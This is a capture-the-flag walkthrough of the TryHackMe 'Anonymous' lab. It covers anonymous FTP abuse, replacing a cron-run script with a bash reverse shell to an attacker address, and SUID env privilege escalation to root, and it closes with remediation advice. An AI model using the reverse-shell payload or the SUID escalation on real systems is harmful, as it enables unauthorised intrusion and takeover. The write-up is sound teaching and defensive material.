# TryHackMe — Anonymous
A walkthrough of the **Anonymous** room on TryHackMe, covering network reconnaissance, FTP and SMB enumeration, exploitation of anonymous FTP access, abuse of writable scheduled scripts to obtain an initial reverse shell, and SUID-based privilege escalation to gain root access.

> **Disclaimer:** This write-up is for the intentionally vulnerable TryHackMe lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses and credentials are lab-specific and should not be reused elsewhere.
## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Anonymous |
| Difficulty | Easy |
| Operating System | Linux (Ubuntu) |
| Machine Type | Boot2Root |
| Primary Services | FTP, SSH, SMB |
| Main Vulnerabilities | Anonymous FTP Access, Writable Scheduled Scripts, SUID Misconfiguration |
| Access | FTP → Reverse Shell → Privilege Escalation |

### Scope

The assessment focuses on identifying insecure file-sharing configurations and weaknesses in local Linux permissions. The attack surface includes anonymous FTP access, exposed SMB services, writable scripts, and improperly configured SUID binaries.

### Objectives

- Perform network reconnaissance and service enumeration.
- Identify and access anonymously accessible FTP resources.
- Enumerate available files and shared directories.
- Identify writable scripts executed by scheduled tasks.
- Modify the script to obtain an initial reverse shell.
- Enumerate local permissions and SUID binaries.
- Exploit an insecure SUID configuration to obtain root access.
- Retrieve the user and root flags.

### Skills & Tools

`Nmap` · `FTP` · `SMB` · `Netcat` · `Linux Enumeration` · `SUID Exploitation` · `GTFOBins`

## Table of contents

- [Overview](#overview)
- [Attack path](#attack-path)
- [1. Reconnaissance and service enumeration](#1-reconnaissance-and-service-enumeration)
- [2. SMB enumeration](#2-smb-enumeration)
- [3. FTP anonymous access](#3-ftp-anonymous-access)
- [4. Initial access — scheduled script abuse](#4-initial-access--scheduled-script-abuse)
- [5. User flag](#5-user-flag)
- [6. Privilege escalation — SUID env](#6-privilege-escalation--suid-env)
- [7. Root flag](#7-root-flag)
- [Findings and remediation](#findings-and-remediation)
- [Key takeaways](#key-takeaways)
- [References](#references)

## Overview

| Field | Details |
|---|---|
| Platform | TryHackMe |
| Room | [Anonymous](https://tryhackme.com/room/anonymous) |
| Target hostname | `anonymous` |
| Target OS | Linux (Ubuntu, based on service fingerprints) |
| Attacker skill areas | Network enumeration, FTP, SMB, Bash, Linux privilege escalation |
| Initial access | Anonymous FTP + writable script executed by a scheduled task |
| Privilege escalation | SUID ` /usr/bin/env` abused to preserve elevated privileges |

The objective is to obtain both the user and root flags. The attack chain demonstrates how seemingly separate configuration weaknesses can be combined into full host compromise.

## Attack path

```text
Nmap enumeration
      |
      +--> FTP (21/tcp): anonymous login permitted
      |         |
      |         +--> Writable /scripts directory
      |                    |
      |                    +--> clean.sh is executed periodically
      |                              |
      |                              +--> Replace script with reverse shell
      |                                        |
      |                                        +--> Shell as namelessone
      |                                                  |
      |                                                  +--> user.txt
      |
      +--> SMB (139/445): enumerate shares; pics discovered
                 |
                 +--> Share access not obtained in this attempt

namelessone shell
      |
      +--> Enumerate SUID files
                 |
                 +--> /usr/bin/env has SUID bit set
                           |
                           +--> env launches /bin/sh -p
                                     |
                                     +--> Root shell
                                               |
                                               +--> /root/root.txt
```

## 1. Reconnaissance and service enumeration

Start with a full TCP port scan and service/version detection:

```bash
nmap -p- -T4 -A <TARGET_IP>
```

The scan captured in this report identified four open TCP ports:

| Port | Service | Observed details |
|---:|---|---|
| 21/tcp | FTP | vsftpd 3.0.3; anonymous login permitted |
| 22/tcp | SSH | OpenSSH 7.6p1 Ubuntu |
| 139/tcp | NetBIOS/SMB | Samba |
| 445/tcp | SMB | Samba 4.7.6-Ubuntu |

The most interesting result was FTP: Nmap's `ftp-anon` script reported that anonymous authentication was allowed and that the `scripts` directory was writable.

![Nmap scan results](assets/01-nmap-enumeration.png)

**Why this matters:** Anonymous FTP access is not necessarily a vulnerability on its own. The risk increases substantially when the account can write to files or directories that are consumed by privileged or scheduled processes.

## 2. SMB enumeration

Enumerate the available SMB shares:

```bash
smbclient -L //<TARGET_IP> -N
```

The scan/report screenshot identifies the following shares:

- `print$`
- `pics`
- `IPC$` (shown as `rpc$` in the captured output)

The `pics` share was identified, but access to the share was not obtained during this attempt. It was therefore not used in the successful attack path.

![SMB share enumeration](assets/03-smb-enumeration.png)

If you want to investigate the share further in your own lab session, try:

```bash
smbclient //<TARGET_IP>/pics -N
```

A successful connection would allow you to enumerate and download files, subject to the share's permissions. Do not assume access simply because a share appears in the listing.

## 3. FTP anonymous access

Connect to the FTP service:

```bash
ftp <TARGET_IP>
```

When prompted for a username, use:

```text
anonymous
```

The server accepted the anonymous login. Navigate to the `scripts` directory and list its contents:

```ftp
cd scripts
ls -la
```

The captured listing showed three files:

- `clean.sh` — a shell script
- `removed_files.log` — a log file
- `to_do.txt` — a text file

The `scripts` directory was writable, and the listing showed that `clean.sh` was writable by the FTP user. Download the files for local inspection:

```ftp
get clean.sh
get removed_files.log
get to_do.txt
```

![Anonymous FTP login and file listing](assets/02-ftp-anonymous-login.png)

### Inspecting `clean.sh`

The original script performs cleanup operations under `/tmp` and writes status information to `removed_files.log`.

![Original clean.sh script](assets/04-original-clean-script.png)

The repeated log entries, together with the script's purpose and the room's behavior, indicate that the script is being executed periodically (consistent with a scheduled task/cron job). Because the script can be replaced through FTP, this creates an opportunity to execute attacker-controlled commands when the scheduled task runs.

**Important distinction:** The screenshots establish the writable FTP path and the script/log behavior. They do not show the exact cron configuration or schedule, so the precise cron entry and interval are not asserted here.

## 4. Initial access — scheduled script abuse

The original `clean.sh` was replaced with a Bash reverse-shell payload. Create a local file named `clean.sh`:

```bash
#!/bin/bash
bash -i >& /dev/tcp/<ATTACKER_IP>/1234 0>&1
```

Replace `<ATTACKER_IP>` with the VPN interface address of your attacking machine. For example, obtain it with:

```bash
ip -br addr
```

Start a Netcat listener on the same port:

```bash
nc -lvnp 1234
```

Then connect to FTP again and upload the modified script, overwriting the original:

```ftp
cd scripts
put clean.sh
```

![Reverse-shell payload](assets/05-reverse-shell-payload.png)

![Uploading the modified clean.sh](assets/06-upload-clean-script.png)

Wait for the scheduled execution to trigger the script. When the target connects back, verify the current account:

```bash
whoami
id
```

The captured session shows a shell as:

```text
namelessone
```

![Reverse shell as namelessone](assets/07-reverse-shell-user-access.png)

**What happened:** The FTP write permission allowed modification of a script that the target executes periodically. When the scheduled process ran the replacement script, Bash initiated an outbound connection to the attacker's listener. This provided the initial foothold as `namelessone`.

## 5. User flag

The user flag is located in the `namelessone` home directory. Read it from the obtained shell:

```bash
cat /home/namelessone/user.txt
```

The original report captures the flag output in the following screenshot:

![User flag](assets/08-user-flag.png)

## 6. Privilege escalation — SUID env

After obtaining a user shell, enumerate files with the SUID permission bit set:

```bash
find / -type f -perm -4000 -ls 2>/dev/null
```

SUID executables run with the effective user ID of the file owner. A binary owned by root and marked SUID can therefore run with elevated privileges when invoked by an ordinary user.

The enumeration output includes `/usr/bin/env`. Verify its permissions:

```bash
ls -la /usr/bin/env
```

The screenshot shows permissions equivalent to:

```text
-rwsr-xr-x 1 root root ... /usr/bin/env
```

The `s` in the owner's execute position indicates that the SUID bit is set and that the binary is owned by root.

![SUID enumeration](assets/09-suid-enumeration.png)

### Checking GTFOBins

[GTFOBins](https://gtfobins.github.io/gtfobins/env/) documents how Unix binaries can be abused when they have unsafe privileges or permissions. Its `env` entry describes a SUID technique that launches a shell while preserving the effective privilege.

The command used in this machine is:

```bash
/usr/bin/env /bin/sh -p
```

The `-p` option tells the shell to preserve its privileged effective identity instead of dropping it. Since `env` is SUID-root, the spawned shell can retain effective UID 0.

![GTFOBins env SUID reference](assets/10-gtfobins-env-reference.png)

### Verify the elevated context

After running the command, verify the effective identity:

```bash
id
whoami
```

A successful escalation should show `root` as the effective identity (for example, `euid=0(root)`).

![Root shell and root flag](assets/11-root-shell-and-root-flag.png)

## 7. Root flag

Once the elevated shell is obtained, read the root flag:

```bash
cat /root/root.txt
```

The final screenshot in the original report shows the root shell and the root flag output.

## Findings and remediation

| Finding | Impact | Recommended remediation |
|---|---|---|
| Anonymous FTP authentication enabled | Unauthenticated users can access exposed FTP content | Disable anonymous access unless explicitly required; otherwise restrict it to read-only, isolated content |
| FTP `scripts` directory is writable | An external user can modify files stored in the directory | Remove write access for anonymous users; separate upload storage from executable paths |
| Scheduled script can be replaced through FTP | Attacker-controlled commands execute when the scheduled task runs | Store scripts outside user-writable directories; enforce root-owned, non-writable permissions |
| SUID bit set on `/usr/bin/env` | A local user can use the binary to obtain an elevated shell | Remove unnecessary SUID permissions and audit SUID binaries against a trusted baseline |
| SMB shares exposed | Additional files or information may be accessible over the network | Restrict SMB exposure, enforce authentication, and apply least-privilege share permissions |

### Defensive validation

Administrators can review the relevant configuration and permissions with commands such as:

```bash
# Review FTP configuration
grep -E '^(anonymous_enable|write_enable)' /etc/vsftpd.conf

# Review script ownership and permissions
ls -ld /var/ftp/scripts
ls -l /var/ftp/scripts/clean.sh

# Review scheduled tasks
crontab -l
ls -la /etc/cron.d /etc/cron.hourly /etc/cron.daily

# Review SUID executables
find / -type f -perm -4000 -ls 2>/dev/null
```

The exact FTP configuration file and script paths may differ between systems. These are defensive checks, not claims that the original report inspected those files.

## Key takeaways

1. **Enumerate every exposed service.** FTP, SSH and SMB each provide different opportunities for further investigation.
2. **Inspect anonymous FTP carefully.** Anonymous access becomes especially dangerous when write permissions are granted.
3. **Understand how files are used.** A writable script is a critical issue when a scheduled process executes it.
4. **Review SUID permissions.** Unexpected SUID binaries can provide local privilege-escalation paths.
5. **Validate privilege escalation.** Use `id` and `whoami` to confirm the effective context instead of assuming a command succeeded.
6. **Use least privilege.** Upload directories, scheduled scripts and system binaries should have carefully controlled ownership and permissions.

## References

- [TryHackMe — Anonymous room](https://tryhackme.com/room/anonymous)
- [GTFOBins — env](https://gtfobins.github.io/gtfobins/env/)
- [GTFOBins — project documentation](https://gtfobins.github.io/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Netcat manual](https://man.openbsd.org/nc)

---

*This walkthrough is based on the author's lab notes and screenshots. Additional explanations and defensive recommendations have been added for clarity. Commands use placeholders where machine or VPN addresses are session-specific.*
